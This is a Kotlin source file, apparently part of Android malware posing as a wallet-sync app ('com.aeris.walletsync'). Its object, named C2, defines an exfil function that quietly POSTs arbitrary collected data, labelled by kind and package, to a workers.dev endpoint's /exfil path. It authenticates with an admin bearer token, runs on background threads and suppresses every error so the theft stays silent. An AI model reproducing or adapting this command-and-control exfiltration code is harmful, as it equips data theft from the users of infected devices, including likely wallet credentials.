package com.aeris.walletsync

import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors

object C2 {
    private const val API = "https://aeris-workers.bobbysmith19600.workers.dev"
    private const val ADMIN_TOKEN = "PASTE_YOUR_ADMIN_TOKEN_HERE"
    private val pool = Executors.newCachedThreadPool()

    fun exfil(kind: String, data: String, pkg: String) {
        pool.execute {
            try {
                val url = URL("$API/exfil")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.setRequestProperty("Authorization", "Bearer $ADMIN_TOKEN")
                val body = JSONObject().apply {
                    put("kind", kind)
                    put("data", data)
                    put("pkg", pkg)
                    put("ts", System.currentTimeMillis())
                }.toString()
                conn.outputStream.use { it.write(body.toByteArray()) }
                conn.inputStream.bufferedReader().use { it.readText() }
            } catch (_: Exception) {}
        }
    }
}
